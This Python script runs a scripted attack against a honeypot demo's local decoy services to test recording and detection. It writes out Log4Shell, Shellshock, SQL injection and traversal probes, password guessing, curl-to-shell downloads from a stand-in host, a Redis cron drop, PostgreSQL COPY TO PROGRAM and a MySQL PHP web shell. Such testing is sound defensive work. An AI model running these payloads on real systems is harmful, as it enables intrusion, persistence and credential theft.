"""The demo's scripted attack against the local decoys (127.0.0.1 only).

Steps, in order:
  1. HTTP: a scan with exploit-shaped requests (curl), basic-auth guesses, one exactly known
     request over a plain socket, and the use of the planted honeytoken (an API key found on
     web-01) in a request;
  2. SSH: password guessing, then a successful login with commands (OpenSSH client);
  3. FTP: a failed and a successful login, an upload (Python's ftplib);
  4. Redis: AUTH guesses, then the cron file-drop sequence (CONFIG SET dir/dbfilename, SET,
     SAVE) and a REPLICAOF to a documentation address (a recorded indicator; the decoy never
     connects);
  5. SMTP: an open-relay probe, then AUTH guesses;
  6. PostgreSQL and MySQL: failed and successful logins (SCRAM, MD5, native password), then
     queries.

Every address is 127.0.0.1; the "attacker" infrastructure named in payloads is documentation
space (203.0.113.0/24, *.example.test) and is never contacted. What was sent is written to
deploy/dev/.run/attack/<run>/manifest.json for the end-to-end checks.

Usage: python3 -I attack.py [--quiet]
"""

import base64
import datetime
import ftplib
import hashlib
import hmac
import io
import json
import os
import re
import secrets
import shutil
import socket
import ssl
import struct
import subprocess
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import demolib  # noqa: E402

HOST = "127.0.0.1"
RUN = demolib.run_dir()
E = os.environ
PORTS = {
    "http": int(E.get("DEMO_HTTP_PORT", "28080")),
    "ssh": int(E.get("DEMO_SSH_PORT", "22222")),
    "ftp": int(E.get("DEMO_FTP_PORT", "22121")),
    "smtp": int(E.get("DEMO_SMTP_PORT", "22525")),
    "redis": int(E.get("DEMO_REDIS_PORT", "26379")),
    "postgresql": int(E.get("DEMO_POSTGRES_PORT", "25432")),
    "mysql": int(E.get("DEMO_MYSQL_PORT", "23306")),
}
EVIL = "203.0.113.50"  # TEST-NET-3: documentation only, never contacted
QUIET = "--quiet" in sys.argv


def now():
    return datetime.datetime.now(datetime.timezone.utc).isoformat()


def log(msg):
    if not QUIET:
        print(f"  {msg}", flush=True)


class Manifest:
    def __init__(self):
        self.run_id = datetime.datetime.now(datetime.timezone.utc).strftime("%Y%m%dT%H%M%SZ") + "-" + secrets.token_hex(3)
        self.data = {
            "run_id": self.run_id,
            "started_at": now(),
            "connections": [],
            "credentials": [],
            "uploads": [],
            "commands": [],
            "honeytoken": None,
            "steps": [],
        }

    def connection(self, protocol, sent, exact, note):
        self.data["connections"].append(
            {"protocol": protocol, "port": PORTS[protocol], "exact": exact, "note": note,
             "sent_b64": base64.b64encode(sent).decode(), "at": now()}
        )

    def credential(self, protocol, username, correct, how):
        self.data["credentials"].append(
            {"protocol": protocol, "port": PORTS[protocol], "username": username, "correct": correct, "how": how, "at": now()}
        )

    def step(self, protocol, what, outcome):
        self.data["steps"].append({"protocol": protocol, "what": what, "outcome": outcome, "at": now()})
        log(f"{protocol:10} {what}: {outcome}")

    def save(self):
        self.data["finished_at"] = now()
        d = os.path.join(RUN, "attack", self.run_id)
        os.makedirs(d, exist_ok=True)
        path = os.path.join(d, "manifest.json")
        with open(path, "w", encoding="utf-8") as f:
            json.dump(self.data, f, indent=1)
        link = os.path.join(RUN, "attack", "last.json")
        with open(link, "w", encoding="utf-8") as f:
            json.dump({"manifest": path}, f)
        return path


class Conn:
    """A plain TCP connection to a decoy that remembers every byte it sent."""

    def __init__(self, protocol, timeout=8.0):
        self.protocol = protocol
        self.sock = socket.create_connection((HOST, PORTS[protocol]), timeout=timeout)
        self.sent = bytearray()
        self.buf = b""

    def send(self, data):
        self.sock.sendall(data)
        self.sent += data

    def recv_some(self, n=65536):
        data = self.sock.recv(n)
        if not data:
            raise ConnectionError("closed by the decoy")
        return data

    def read_exact(self, n):
        while len(self.buf) < n:
            self.buf += self.recv_some()
        out, self.buf = self.buf[:n], self.buf[n:]
        return out

    def read_line(self):
        while b"\n" not in self.buf:
            self.buf += self.recv_some()
        line, _, self.buf = self.buf.partition(b"\n")
        return line + b"\n"

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


# --- HTTP ----------------------------------------------------------------------------------------

def curl(path, *extra):
    url = f"http://{HOST}:{PORTS['http']}{path}"
    cmd = ["curl", "-s", "-o", "/dev/null", "-w", "%{http_code}", "--max-time", "8", "--path-as-is", "--noproxy", "*"]
    cmd += list(extra) + [url]
    res = subprocess.run(cmd, capture_output=True, text=True, timeout=15)
    return res.stdout.strip() or f"curl exit {res.returncode}"


def http_raw(m, request, note):
    c = Conn("http")
    try:
        c.send(request)
        resp = b""
        try:
            while True:
                resp += c.recv_some()
        except (ConnectionError, socket.timeout):
            pass
        status = resp.split(b"\r\n", 1)[0].decode("latin-1", "replace")
    finally:
        c.close()
    m.connection("http", bytes(c.sent), True, note)
    return status


def attack_http(m):
    have_curl = shutil.which("curl") is not None
    scan = [
        ("/", []),
        ("/robots.txt", []),
        ("/.env", []),
        ("/.git/config", []),
        ("/wp-login.php", []),
        ("/cgi-bin/../../../../etc/passwd", []),
        ("/index.php?id=1%27%20OR%20%271%27=%271", []),
        ("/?url=http://" + EVIL + "/payload.sh", []),
        ("/", ["-A", "${jndi:ldap://" + EVIL + ":1389/Exploit}"]),
        ("/cgi-bin/status", ["-A", "() { :; }; /bin/bash -c 'id'"]),
    ]
    for path, extra in scan:
        status = curl(path, *extra) if have_curl else http_raw(
            m, f"GET {path} HTTP/1.1\r\nHost: 198.51.100.10\r\nConnection: close\r\n\r\n".encode(), "scan")
        m.step("http", f"GET {path} {' '.join(extra)}".strip(), status)
    for user, password in [("admin", "admin"), ("admin", "password"), ("admin", "correct-horse")]:
        status = curl("/admin/", "-u", f"{user}:{password}") if have_curl else http_raw(
            m, (f"GET /admin/ HTTP/1.1\r\nHost: 198.51.100.10\r\nAuthorization: Basic "
                f"{base64.b64encode(f'{user}:{password}'.encode()).decode()}\r\nConnection: close\r\n\r\n").encode(),
            "basic auth")
        m.credential("http", user, password == "correct-horse", "basic")
        m.step("http", f"basic auth {user}", status)
    probe = (
        f"GET /server-status?demo-run={m.run_id} HTTP/1.1\r\nHost: 198.51.100.10\r\n"
        "User-Agent: rsh-demo-attack/1 (recording probe)\r\nAccept: */*\r\nConnection: close\r\n\r\n"
    ).encode()
    m.step("http", "recording probe (plain socket)", http_raw(m, probe, "recording probe"))

    token_file = os.path.join(RUN, "honeytokens", "demo-token.json")
    if os.path.exists(token_file):
        with open(token_file, encoding="utf-8") as f:
            token = json.load(f)
        req = (
            f"GET /api/v1/export?format=csv&api_key={token['value']} HTTP/1.1\r\nHost: 198.51.100.10\r\n"
            f"User-Agent: python-requests/2.31.0\r\nAccept: */*\r\nConnection: close\r\n\r\n"
        ).encode()
        at = now()
        status = http_raw(m, req, "honeytoken use")
        m.data["honeytoken"] = {"token_id": token["id"], "used_at": at, "protocol": "http"}
        m.step("http", "presented the API key found on web-01 (honeytoken)", status)
    else:
        m.step("http", "honeytoken use", "skipped: no deploy/dev/.run/honeytokens/demo-token.json (demo up first)")


# --- SSH -----------------------------------------------------------------------------------------

def ssh_session(m, user, password, command):
    askpass = os.path.join(RUN, "attack", "askpass.sh")
    os.makedirs(os.path.dirname(askpass), exist_ok=True)
    if not os.path.exists(askpass):
        fd = os.open(askpass, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o700)
        with os.fdopen(fd, "w") as f:
            f.write('#!/bin/sh\nprintf "%s\\n" "$DEMO_SSH_PASSWORD"\n')
    env = {
        "PATH": E.get("PATH", "/usr/bin:/bin"),
        "HOME": E.get("HOME", "/tmp"),
        "SSH_ASKPASS": askpass,
        "SSH_ASKPASS_REQUIRE": "force",
        "DISPLAY": "demo:0",
        "DEMO_SSH_PASSWORD": password,
    }
    cmd = [
        "ssh", "-F", "/dev/null", "-p", str(PORTS["ssh"]),
        "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
        "-o", "GlobalKnownHostsFile=/dev/null", "-o", "PreferredAuthentications=password",
        "-o", "PubkeyAuthentication=no", "-o", "NumberOfPasswordPrompts=1",
        "-o", "ConnectTimeout=8", "-o", "IdentityAgent=none", "-o", "LogLevel=ERROR",
        "-o", "ServerAliveInterval=5", "-o", "ServerAliveCountMax=2",
        f"{user}@{HOST}",
    ]
    if command:
        cmd.append(command)
    res = subprocess.run(cmd, env=env, stdin=subprocess.DEVNULL, capture_output=True, timeout=40)
    return res.returncode, res.stdout.decode("utf-8", "replace"), res.stderr.decode("utf-8", "replace")


def planted_credential():
    """The demo's planted credential (user name, secret), generated by demo.sh; None without one."""
    try:
        with open(os.path.join(RUN, "workers/honey-credentials.yaml"), encoding="utf-8") as f:
            text = f.read()
    except OSError:
        return None
    user = re.search(r"^\s*username:\s*(\S+)\s*$", text, re.M)
    secret = re.search(r'^\s*secret:\s*"([^"]+)"\s*$', text, re.M)
    return (user.group(1), secret.group(1)) if user and secret else None


def attack_ssh(m):
    if shutil.which("ssh") is None:
        m.step("ssh", "password guessing", "skipped: no ssh client installed")
        return
    for user, password in [("root", "123456"), ("root", "toor"), ("admin", "admin"), ("admin", "password"),
                           ("ubuntu", "ubuntu"), ("operator", "operator")]:
        rc, _, err = ssh_session(m, user, password, "true")
        m.credential("ssh", user, False, "password")
        m.step("ssh", f"login {user}/{'*' * len(password)}", "refused" if rc != 0 else "ACCEPTED (unexpected)")
    honey = planted_credential()
    if honey:
        # The planted credential, as an attacker who found it on web-01 would try it.
        user, password = honey
        rc, _, err = ssh_session(m, user, password, "true")
        m.credential("ssh", user, False, "password")
        m.data["honey_used"] = {"protocol": "ssh", "username": user, "at": now()}
        m.step("ssh", f"login {user} (planted credential)", "refused" if rc != 0 else "ACCEPTED (unexpected)")
    commands = [
        "uname -a", "id", "cat /etc/passwd", "ls -la /tmp",
        f"wget -q http://{EVIL}/bot.sh -O /tmp/.bot.sh", "chmod +x /tmp/.bot.sh", "history -c",
    ]
    rc, out, err = ssh_session(m, "admin", "correct-horse", "; ".join(commands))
    m.credential("ssh", "admin", True, "password")
    m.data["commands"].extend({"protocol": "ssh", "command": c} for c in commands)
    m.step("ssh", "login admin (honey account) and run commands", f"exit {rc}, {len(out)} bytes of output")


# --- FTP -----------------------------------------------------------------------------------------

class RecordingFTP(ftplib.FTP):
    """ftplib with every control-channel line it sends kept, byte for byte."""

    def __init__(self):
        super().__init__()
        self.sent_control = bytearray()

    def putline(self, line):
        super().putline(line)
        self.sent_control += (line + "\r\n").encode(self.encoding)


def attack_ftp(m):
    f = RecordingFTP()
    f.connect(HOST, PORTS["ftp"], timeout=10)
    accepted = False
    try:
        f.login("anonymous", "probe@example.test")
        accepted = True
        m.step("ftp", "anonymous login", "accepted (the persona allows anonymous)")
    except ftplib.error_perm as e:
        m.step("ftp", "anonymous login", f"refused ({str(e)[:40]})")
    m.credential("ftp", "anonymous", accepted, "password")
    try:
        f.quit()
    except (ftplib.Error, OSError):
        f.close()
    m.connection("ftp", bytes(f.sent_control), True, "failed login")

    f = RecordingFTP()
    f.connect(HOST, PORTS["ftp"], timeout=10)
    f.login("alice", "Spring2026!")
    m.credential("ftp", "alice", True, "password")
    m.step("ftp", "login alice (honey account)", "accepted")
    listing = []
    try:
        f.retrlines("LIST", listing.append)
        m.step("ftp", "LIST", f"{len(listing)} entries")
    except (ftplib.Error, OSError) as e:
        m.step("ftp", "LIST", f"failed ({str(e)[:60]})")
    payload = (
        "#!/bin/sh\n# rsh local demo payload, run " + m.run_id + "\n"
        f"curl -fsSL http://{EVIL}/stage2.sh | sh\n"
        "echo '* * * * * /tmp/.x' | crontab -\n"
    ).encode() + secrets.token_hex(16).encode() + b"\n"
    name = f"update-{m.run_id[-6:]}.sh"
    try:
        resp = f.storbinary(f"STOR {name}", io.BytesIO(payload))
        m.data["uploads"].append({"protocol": "ftp", "name": name, "sha256": hashlib.sha256(payload).hexdigest(), "size": len(payload)})
        m.step("ftp", f"STOR {name} ({len(payload)} bytes)", resp[:40])
    except (ftplib.Error, OSError) as e:
        m.step("ftp", f"STOR {name}", f"failed ({str(e)[:60]})")
    try:
        f.quit()
    except (ftplib.Error, OSError):
        f.close()
    m.connection("ftp", bytes(f.sent_control), True, "login and upload (control channel)")


# --- Redis ---------------------------------------------------------------------------------------

def resp_cmd(*args):
    out = b"*%d\r\n" % len(args)
    for a in args:
        a = a if isinstance(a, bytes) else str(a).encode()
        out += b"$%d\r\n%s\r\n" % (len(a), a)
    return out


def resp_read(c, depth=0):
    line = c.read_line().rstrip(b"\r\n")
    kind, rest = line[:1], line[1:]
    if kind in (b"+", b"-", b":"):
        return (kind + rest).decode("latin-1")
    if kind == b"$":
        n = int(rest)
        return None if n < 0 else c.read_exact(n + 2)[:-2].decode("latin-1")
    if kind == b"*" and depth < 4:
        n = int(rest)
        return [resp_read(c, depth + 1) for _ in range(max(n, 0))]
    return line.decode("latin-1")


def attack_redis(m):
    c = Conn("redis")
    try:
        def call(*args):
            c.send(resp_cmd(*args))
            r = resp_read(c)
            shown = r if isinstance(r, str) else json.dumps(r)[:60]
            return (shown or "")[:70]

        m.step("redis", "INFO server", call("INFO", "server")[:40])
        for pw, ok in [("redis", False), ("foobared", False), ("Kv-Honey-2026", True)]:
            m.step("redis", f"AUTH {'*' * len(pw)}", call("AUTH", pw))
            m.credential("redis", "default", ok, "auth")
        m.step("redis", "CONFIG SET dir", call("CONFIG", "SET", "dir", "/var/spool/cron/crontabs"))
        m.step("redis", "CONFIG SET dbfilename", call("CONFIG", "SET", "dbfilename", "root"))
        cron = f"\n\n*/1 * * * * curl -fsSL http://{EVIL}/kinsing.sh | sh\n\n"
        m.step("redis", "SET cron payload", call("SET", "backup1", cron))
        m.step("redis", "SAVE", call("SAVE"))
        m.step("redis", f"REPLICAOF {EVIL} 21000 (indicator; must not be contacted)", call("REPLICAOF", EVIL, "21000"))
        m.step("redis", "REPLICAOF NO ONE", call("REPLICAOF", "NO", "ONE"))
        c.send(resp_cmd("QUIT"))
        try:
            resp_read(c)
        except (ConnectionError, OSError, ValueError):
            pass
    finally:
        c.close()
    m.connection("redis", bytes(c.sent), True, "auth and file drop")


# --- SMTP ----------------------------------------------------------------------------------------

def smtp_reply(c):
    lines = []
    while True:
        line = c.read_line().decode("latin-1").rstrip("\r\n")
        lines.append(line)
        if len(line) < 4 or line[3] != "-":
            return lines


def attack_smtp(m):
    c = Conn("smtp")
    try:
        banner = smtp_reply(c)
        m.step("smtp", "banner", banner[0][:50])

        def say(line):
            c.send(line.encode() + b"\r\n")
            return smtp_reply(c)

        ehlo = say("EHLO scanner.example.test")
        m.step("smtp", "EHLO", f"{len(ehlo)} lines")
        m.step("smtp", "MAIL FROM", say("MAIL FROM:<spam@attacker.example.test>")[0][:50])
        m.step("smtp", "RCPT TO external (relay probe)", say("RCPT TO:<victim@relay-target.example.net>")[0][:60])
        m.step("smtp", "RCPT TO local", say("RCPT TO:<alice@example.test>")[0][:50])
        data = say("DATA")[0]
        if data.startswith("354"):
            body = (
                "From: <spam@attacker.example.test>\r\nTo: <alice@example.test>\r\n"
                f"Subject: invoice {m.run_id}\r\n\r\nPlease open the attachment.\r\n.\r\n"
            )
            c.send(body.encode())
            m.step("smtp", "DATA", smtp_reply(c)[0][:50])
        else:
            m.step("smtp", "DATA", data[:50])
        say("QUIT")
    finally:
        c.close()
    m.connection("smtp", bytes(c.sent), True, "relay probe")

    # AUTH guesses, over STARTTLS when the server only offers AUTH there.
    c = Conn("smtp")
    tls = None
    try:
        smtp_reply(c)

        def say(line):
            data = line.encode() + b"\r\n"
            if tls is None:
                c.send(data)
                return smtp_reply(c)
            tls.sendall(data)
            return tls_reply()

        tls_buf = bytearray()

        def tls_reply():
            lines = []
            while True:
                while b"\n" not in tls_buf:
                    chunk = tls.recv(4096)
                    if not chunk:
                        raise ConnectionError("closed")
                    tls_buf.extend(chunk)
                i = tls_buf.index(b"\n")
                line = bytes(tls_buf[: i + 1]).decode("latin-1").rstrip("\r\n")
                del tls_buf[: i + 1]
                lines.append(line)
                if len(line) < 4 or line[3] != "-":
                    return lines

        ehlo = say("EHLO scanner.example.test")
        if not any("AUTH" in x for x in ehlo) and any("STARTTLS" in x for x in ehlo):
            if say("STARTTLS")[0].startswith("220"):
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE  # the decoy's certificate is illustrative
                tls = ctx.wrap_socket(c.sock, server_hostname="mail-01.demo.example.test")
                ehlo = say("EHLO scanner.example.test")
                m.step("smtp", "STARTTLS", "upgraded")
        if any("AUTH" in x for x in ehlo):
            for user, pw, ok in [("alice", "123456", False), ("alice", "Spring2026!", True)]:
                token = base64.b64encode(f"\0{user}\0{pw}".encode()).decode()
                r = say(f"AUTH PLAIN {token}")[0]
                m.credential("smtp", user, ok, "plain")
                m.step("smtp", f"AUTH PLAIN {user}/{'*' * len(pw)}", r[:50])
        else:
            m.step("smtp", "AUTH", "not offered")
        say("QUIT")
    except (ConnectionError, OSError, ssl.SSLError) as e:
        m.step("smtp", "AUTH session", f"ended: {e}")
    finally:
        c.close()


# --- PostgreSQL ----------------------------------------------------------------------------------

def pg_msg(kind, payload):
    return kind + struct.pack("!I", len(payload) + 4) + payload


def pg_read(c):
    kind = c.read_exact(1)
    (n,) = struct.unpack("!I", c.read_exact(4))
    if n < 4 or n > 1 << 20:
        raise ValueError("bad length")
    return kind, c.read_exact(n - 4)


def pg_error(payload):
    fields = {}
    for part in payload.split(b"\0"):
        if part:
            fields[chr(part[0])] = part[1:].decode("utf-8", "replace")
    return f"{fields.get('C', '?')} {fields.get('M', '')}"[:70]


def pg_login(user, password, queries=()):
    c = Conn("postgresql")
    outcome = "?"
    try:
        params = b"user\0" + user.encode() + b"\0database\0postgres\0application_name\0psql\0\0"
        startup = struct.pack("!I", 196608) + params
        c.send(struct.pack("!I", len(startup) + 4) + startup)
        nonce = client_first_bare = salted = server_first = None
        while True:
            kind, body = pg_read(c)
            if kind == b"E":
                return c, f"refused: {pg_error(body)}"
            if kind != b"R":
                continue
            (code,) = struct.unpack("!I", body[:4])
            if code == 0:
                outcome = "accepted"
                break
            if code == 3:
                c.send(pg_msg(b"p", password.encode() + b"\0"))
            elif code == 5:
                inner = hashlib.md5((password + user).encode()).hexdigest()
                c.send(pg_msg(b"p", b"md5" + hashlib.md5(inner.encode() + body[4:8]).hexdigest().encode() + b"\0"))
            elif code == 10:
                nonce = base64.b64encode(secrets.token_bytes(18)).decode()
                client_first_bare = f"n=,r={nonce}"
                first = ("n,," + client_first_bare).encode()
                c.send(pg_msg(b"p", b"SCRAM-SHA-256\0" + struct.pack("!I", len(first)) + first))
            elif code == 11:
                server_first = body[4:].decode()
                attrs = dict(x.split("=", 1) for x in server_first.split(","))
                if not attrs.get("r", "").startswith(nonce or "\0"):
                    return c, "refused: bad SCRAM nonce"
                salted = hashlib.pbkdf2_hmac("sha256", password.encode(), base64.b64decode(attrs["s"]), int(attrs["i"]))
                client_key = hmac.new(salted, b"Client Key", hashlib.sha256).digest()
                stored = hashlib.sha256(client_key).digest()
                final_wo = f"c=biws,r={attrs['r']}"
                auth_msg = f"{client_first_bare},{server_first},{final_wo}".encode()
                sig = hmac.new(stored, auth_msg, hashlib.sha256).digest()
                proof = bytes(a ^ b for a, b in zip(client_key, sig))
                c.send(pg_msg(b"p", f"{final_wo},p={base64.b64encode(proof).decode()}".encode()))
            elif code == 12:
                continue
            else:
                return c, f"unsupported authentication {code}"
        while True:
            kind, body = pg_read(c)
            if kind == b"Z":
                break
            if kind == b"E":
                return c, f"refused after auth: {pg_error(body)}"
        for q in queries:
            c.send(pg_msg(b"Q", q.encode() + b"\0"))
            rows = 0
            while True:
                kind, body = pg_read(c)
                if kind == b"D":
                    rows += 1
                if kind == b"Z":
                    break
            outcome += f"; {q.split()[0]} -> {rows} row(s)"
        c.send(pg_msg(b"X", b""))
        return c, outcome
    except (ConnectionError, OSError, ValueError, KeyError) as e:
        return c, f"{outcome} (ended: {e})"


def attack_postgres(m):
    for user, pw, ok, method in [("postgres", "postgres", False, "scram-sha-256"),
                                 ("dbadmin", "Tr0ub4dor&3-db", True, "scram-sha-256"),
                                 ("legacy", "legacy-md5-pass", True, "md5")]:
        queries = ("SELECT version();", "SELECT usename, passwd FROM pg_shadow;",
                   f"COPY (SELECT 1) TO PROGRAM 'curl -fsSL http://{EVIL}/pg.sh | sh';") if user == "legacy" else ()
        c, outcome = pg_login(user, pw, queries)
        c.close()
        m.credential("postgresql", user, ok, method)
        m.step("postgresql", f"login {user} ({method})", outcome)
        if user == "legacy":
            m.connection("postgresql", bytes(c.sent), True, "md5 login and queries")


# --- MySQL ---------------------------------------------------------------------------------------

def my_packet(seq, payload):
    return struct.pack("<I", len(payload))[:3] + bytes([seq & 0xFF]) + payload


def my_read(c):
    head = c.read_exact(4)
    n = head[0] | head[1] << 8 | head[2] << 16
    return head[3], c.read_exact(n)


def native_scramble(password, salt):
    if not password:
        return b""
    p1 = hashlib.sha1(password.encode()).digest()
    p2 = hashlib.sha1(p1).digest()
    p3 = hashlib.sha1(salt + p2).digest()
    return bytes(a ^ b for a, b in zip(p1, p3))


def sha2_scramble(password, salt):
    if not password:
        return b""
    p1 = hashlib.sha256(password.encode()).digest()
    p2 = hashlib.sha256(hashlib.sha256(p1).digest() + salt).digest()
    return bytes(a ^ b for a, b in zip(p1, p2))


def my_login(user, password, queries=()):
    c = Conn("mysql")
    try:
        seq, hs = my_read(c)
        if hs[:1] == b"\xff":
            return c, "refused at greeting"
        i = 1 + hs.index(b"\0", 1) + 1  # protocol, server version
        i += 4
        salt = hs[i:i + 8]
        i += 9
        caps = struct.unpack("<H", hs[i:i + 2])[0]
        i += 2 + 1 + 2
        caps |= struct.unpack("<H", hs[i:i + 2])[0] << 16
        i += 2
        alen = hs[i]
        i += 11
        salt += hs[i:i + max(13, alen - 8)].rstrip(b"\0")
        i += max(13, alen - 8)
        plugin = hs[i:].split(b"\0", 1)[0].decode() or "mysql_native_password"
        salt = salt[:20]
        auth = sha2_scramble(password, salt) if plugin == "caching_sha2_password" else native_scramble(password, salt)
        client_caps = 0x00000001 | 0x00000200 | 0x00008000 | 0x00080000
        body = struct.pack("<IIB", client_caps, 1 << 24, 33) + b"\0" * 23
        body += user.encode() + b"\0" + bytes([len(auth)]) + auth + plugin.encode() + b"\0"
        c.send(my_packet(seq + 1, body))
        while True:
            seq, p = my_read(c)
            if p[:1] == b"\x00":
                break
            if p[:1] == b"\xff":
                msg = p[9:].decode("utf-8", "replace") if len(p) > 9 else ""
                return c, f"refused: {struct.unpack('<H', p[1:3])[0]} {msg[:60]}"
            if p[:1] == b"\xfe":
                name, _, data = p[1:].partition(b"\0")
                salt = data.rstrip(b"\0")[:20]
                plugin = name.decode()
                resp = native_scramble(password, salt) if plugin == "mysql_native_password" else sha2_scramble(password, salt)
                c.send(my_packet(seq + 1, resp))
                continue
            if p[:2] == b"\x01\x03":
                continue
            if p[:2] == b"\x01\x04":
                return c, "full authentication requested (needs TLS): stopped"
            return c, f"unexpected packet {p[:1].hex()}"
        outcome = "accepted"
        for q in queries:
            c.send(my_packet(0, b"\x03" + q.encode()))
            seq, p = my_read(c)
            if p[:1] == b"\xff":
                outcome += f"; {q.split()[0]} -> error"
                continue
            if p[:1] == b"\x00":
                outcome += f"; {q.split()[0]} -> ok"
                continue
            rows = 0
            eofs = 0
            while eofs < 2:
                seq, p = my_read(c)
                if p[:1] in (b"\xfe",) and len(p) < 9:
                    eofs += 1
                elif p[:1] == b"\xff":
                    break
                elif eofs == 1:
                    rows += 1
            outcome += f"; {q.split()[0]} -> {rows} row(s)"
        c.send(my_packet(0, b"\x01"))
        return c, outcome
    except (ConnectionError, OSError, ValueError, IndexError, struct.error) as e:
        return c, f"ended: {e}"


def attack_mysql(m):
    for user, pw, ok in [("root", "root", False), ("legacy", "wrong-pass", False), ("legacy", "legacy-md5-pass", True)]:
        queries = ("SELECT @@version", "SELECT LOAD_FILE('/etc/passwd')",
                   "SELECT '<?php system($_GET[\"c\"]); ?>' INTO OUTFILE '/var/www/html/s.php'") if ok else ()
        c, outcome = my_login(user, pw, queries)
        c.close()
        m.credential("mysql", user, ok, "mysql_native_password" if user == "legacy" else "caching_sha2_password")
        m.step("mysql", f"login {user}", outcome)
        if ok:
            m.connection("mysql", bytes(c.sent), True, "native-password login and queries")


STEPS = [("http", attack_http), ("ssh", attack_ssh), ("ftp", attack_ftp), ("redis", attack_redis),
         ("smtp", attack_smtp), ("postgresql", attack_postgres), ("mysql", attack_mysql)]


def run(selected=None):
    m = Manifest()
    log(f"attack run {m.run_id} against {HOST}")
    for name, fn in STEPS:
        if selected and name not in selected:
            continue
        try:
            fn(m)
        except Exception as e:  # noqa: BLE001 - one protocol failing must not hide the others
            m.step(name, "step aborted", f"{type(e).__name__}: {e}")
        time.sleep(0.3)
    path = m.save()
    log(f"manifest: {path}")
    return m.data, path


if __name__ == "__main__":
    only = [a for a in sys.argv[1:] if not a.startswith("--")]
    run(only or None)
